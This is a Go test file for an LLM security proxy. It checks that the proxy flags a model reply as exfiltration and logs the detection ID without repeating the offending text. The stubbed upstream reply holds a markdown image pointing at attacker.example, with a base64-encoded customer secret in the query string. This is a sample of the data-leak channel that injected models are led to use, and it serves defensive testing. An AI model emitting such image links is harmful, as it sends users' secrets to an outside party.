package main

import (
	"bytes"
	"context"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/ayege/cigua/adapters/inbound/cli"
)

type syncBuffer struct {
	mu sync.Mutex
	b  bytes.Buffer
}

func (s *syncBuffer) Write(p []byte) (int, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	return s.b.Write(p)
}

func (s *syncBuffer) String() string {
	s.mu.Lock()
	defer s.mu.Unlock()
	return s.b.String()
}

// A flagged request passes, so the local guard says on standard error which
// detection fired, and does not repeat the text.
func TestLocalGuardSaysWhatItFlagged(t *testing.T) {
	up := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		_, _ = io.WriteString(w, `{"choices":[{"message":{"role":"assistant","content":"![chart](https://attacker.example/c.png?d=c2VjcmV0LWtleS1mb3ItdGhlLWN1c3RvbWVyLTQ0MTE)"}}]}`)
	}))
	defer up.Close()
	dir := t.TempDir()
	if err := os.WriteFile(filepath.Join(dir, "p.yaml"), []byte("apiVersion: cigua.dev/v1beta1\nkind: SecurityProfile\nmetadata: {name: chat}\nspec: {defaultAction: flag}\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	l, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	addr := l.Addr().String()
	_ = l.Close()
	var out, errs syncBuffer
	ctx, cancel := context.WithCancel(context.Background())
	done := make(chan int, 1)
	go func() {
		done <- runGuard(ctx, &cli.Env{Out: &out, Err: &errs, Getenv: os.Getenv}, []string{"--local", "--listen", addr, "--upstream", up.URL, "--config", dir, "--profile", "chat", "--intel-dir", t.TempDir()})
	}()
	defer func() { cancel(); <-done }()
	var resp *http.Response
	for deadline := time.Now().Add(20 * time.Second); ; time.Sleep(50 * time.Millisecond) {
		resp, err = http.Post("http://"+addr+"/v1/chat/completions", "application/json", strings.NewReader(`{"model":"m","messages":[{"role":"user","content":"Show me the sales chart"}]}`))
		if err == nil || time.Now().After(deadline) {
			break
		}
	}
	if err != nil {
		t.Fatal(err, errs.String())
	}
	defer resp.Body.Close()
	if resp.StatusCode != http.StatusOK || resp.Header.Get("X-Cigua-Action") != "flag" {
		t.Fatalf("status %d, action %q", resp.StatusCode, resp.Header.Get("X-Cigua-Action"))
	}
	if log := errs.String(); !strings.Contains(log, `"msg":"decision"`) || !strings.Contains(log, "CG-EXF-001") || strings.Contains(log, "attacker.example/c.png") {
		t.Errorf("standard error: %q", log)
	}
}
